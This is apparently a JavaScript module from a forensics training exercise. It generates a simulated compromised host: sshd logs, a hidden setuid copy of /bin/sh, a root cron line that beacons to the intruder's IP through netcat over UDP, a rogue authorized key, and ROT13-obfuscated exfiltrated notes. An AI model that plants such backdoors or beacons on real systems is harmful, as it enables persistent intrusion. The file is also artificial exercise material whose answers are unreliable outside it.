// Part II, "After the breach": the same break-in as the Part I finale (the
// same address got into the same account), looked at from the machine it
// happened on. breachCase() is derived from the run's code and the time the
// run started, so the files can be dated relative to "now".
import { dice, pad2, rot13, utf8, tar, gzip, b64, sha1 } from '../../lib.js';
import { finaleCase, sshEvents, logText, AUTHLOG } from '../basics/ctf.js';

export { AUTHLOG };
export const HOME = '/home/backup';
export const UID = 1002;                       // backup's uid (it has no passwd entry here)
export const CRONTAB = '/var/spool/cron/crontabs/root';
export const KEYS = `${HOME}/.ssh/authorized_keys`;
export const APPROVED = '/etc/training/approved_keys';
export const BASELINE = '/etc/training/suid.baseline';
export const STOCK_SUID = ['/usr/bin/sudo', '/bin/busybox.suid'];
export const DB = `${HOME}/.cache/db`;
export const IDFILE = `${HOME}/.cache/id`;
export const DESK_PORT = 4444;
export const KNOCK_RANGE = [40000, 40099];
export const LEGIT_CRON = ['0 3 * * * /usr/local/bin/backup.sh', '30 4 * * 0 /bin/sync'];

const MON = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
const B64 = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';
// syslog time of epoch seconds, in UTC like the training machine
export const syslog = (t) => { const d = new Date(t * 1000); return `${MON[d.getUTCMonth()]} ${String(d.getUTCDate()).padStart(2, ' ')} ${[d.getUTCHours(), d.getUTCMinutes(), d.getUTCSeconds()].map(pad2).join(':')}`; };
export const hhmm = (t) => { const d = new Date(t * 1000); return `${pad2(d.getUTCHours())}:${pad2(d.getUTCMinutes())}`; };

const cache = new Map();
export function breachCase(code, now) {
  const key = `${code}@${now}`;
  if (cache.has(key)) return cache.get(key);
  const f = finaleCase(code);
  const d = dice('breach:' + code);
  const nowS = Math.floor(now / 1000);
  const login = nowS - d.int(100, 220) * 60 - d.int(0, 59);
  const logout = login + d.int(16, 24) * 60 + d.int(0, 59);
  const key43 = () => Array.from({ length: 43 }, () => B64[d.int(0, 63)]).join('');
  const sshKey = (who) => `ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI${key43()} ${who}`;
  const approved = ['alice@laptop', 'backup@nas', 'carol@desk', 'ops@jump'].map(sshKey);
  const words = ['amber', 'orbit', 'lantern', 'harbor', 'cobalt', 'meadow', 'signal', 'ember', 'falcon', 'quartz'];
  const c = {
    code, ip: f.ip, decoy: f.decoy, account: f.account,
    login, logout, loginHHMM: hhmm(login),
    suid: `/usr/local/bin/.${d.pick(['sysd', 'kworker', 'dbus-helper', 'fsck-cache'])}`,
    approved, keep: [approved[1], approved[0]], rogue: sshKey('backup@nas'),
    port: d.int(...KNOCK_RANGE), nodeId: d.hex(16), token: d.hex(12).toUpperCase(),
    passphrase: `${d.pick(words)}-${d.pick(words)}-${d.hex(4)}`,
  };
  c.evil = `*/5 * * * * ${c.suid} -c 'echo up | nc -u -w1 ${c.ip} 53'`;
  // offsets from now, in seconds, of what the intruder touched (inside the session)
  const at = (t) => t - nowS;
  c.touched = {
    [c.suid]: at(login + 190), [CRONTAB]: at(login + 330), [KEYS]: at(login + 480),
    [DB]: at(login + 660), [`${HOME}/.ash_history`]: at(logout - 150),
  };
  cache.set(key, c);
  return c;
}

// --- evidence ------------------------------------------------------------------
// today's sshd log: the guessing, the login and the session, then quiet
export function authLog(c, nowS) {
  c = { ...c, ...dice('auth:' + c.code) };
  const ev = sshEvents(c, c.login, { from: c.login - 5 * 3600, to: nowS - 300 });
  ev.push({ t: c.login + 1, line: `pam_unix(sshd:session): session opened for user ${c.account}(uid=${UID}) by (uid=0)` });
  ev.push({ t: c.logout, line: `pam_unix(sshd:session): session closed for user ${c.account}` });
  for (const who of ['alice', 'carol']) ev.push({ t: c.int(c.login - 4 * 3600, nowS - 400), line: `pam_unix(sshd:session): session closed for user ${who}` });
  return logText(c, ev, syslog);
}
export const days = (n) => -n * 86400;
// a home for backup, owned by its uid
export const backupHome = () => [
  { path: `${HOME}/.profile`, owner: UID, mode: 0o644, mtime: days(90), text: 'PATH=$PATH:/usr/local/bin\nexport PATH\n' },
  { path: `${HOME}/.ssh`, owner: UID, dir: true, mode: 0o700, mtime: days(90) },
  { path: `${HOME}/.cache`, owner: UID, dir: true, mode: 0o755, mtime: days(30) },
  { path: HOME, owner: UID, dir: true, mode: 0o755, mtime: days(90) },
];
// the three ways back in, with the legitimate things next to them
export function backdoors(c) {
  const t = c.touched;
  return [
    { path: '/usr/local/bin/backup.sh', owner: 0, mode: 0o755, mtime: days(20), text: '#!/bin/sh\n# nightly backup of /home to the NAS\ntar czf /tmp/home.tgz /home 2>/dev/null\n' },
    { path: c.suid, owner: 0, mode: 0o4755, mtime: t[c.suid], text: '#!/bin/sh\nexec /bin/sh -p "$@"\n' },
    { path: CRONTAB, owner: 0, mode: 0o600, mtime: t[CRONTAB], text: [LEGIT_CRON[0], c.evil, LEGIT_CRON[1]].join('\n') + '\n' },
    { path: KEYS, owner: UID, mode: 0o600, mtime: t[KEYS], text: [c.keep[0], c.rogue, c.keep[1]].join('\n') + '\n' },
    { path: APPROVED, owner: 0, mode: 0o644, mtime: days(40), text: '# keys allowed to log in as backup\n' + c.approved.join('\n') + '\n' },
    { path: BASELINE, owner: 0, mode: 0o644, mtime: days(40), text: '# setuid-root files that belong on this system\n' + STOCK_SUID.join('\n') + '\n' },
  ];
}
// what the intruder packed up: gzip > tar > gzip > reversed, ROT13'd lines
export const notes = (c) => { const d = dice('notes:' + c.code); return [
  'notes from the nas, keep',
  `db host: 10.0.2.${d.int(30, 90)}`,
  `backup share: //nas/backup`,
  `vault passphrase: ${c.passphrase}`,
  'console: keep it on udp, it talks to strangers',
]; };
export async function exfil(c) {
  const hidden = notes(c).map(l => [...rot13(l)].reverse().join('')).join('\n') + '\n';
  const inner = await gzip(utf8(hidden));
  const archive = tar([{ name: 'notes.dat', data: inner, mtime: c.login + 600, uname: 'backup', gname: 'backup', uid: UID, gid: UID }]);
  return { path: DB, owner: UID, mode: 0o644, mtime: c.touched[DB], b64: b64(await gzip(archive)) };
}
// the relay the cron job called: one UDP port in the range, asking for proof
export async function relay(c) {
  const id = `node ${c.nodeId}\n`;
  return {
    files: [{ path: IDFILE, owner: UID, mode: 0o644, mtime: days(30), text: id }],
    service: { port: c.port, title: 'RELAY', intro: 'Identify yourself.',
      questions: [{ ask: `Send the SHA-1 checksum of ${IDFILE}.`, answer: await sha1(utf8(id)) }],
      done: `Accepted. Session token: ${c.token}` },
  };
}
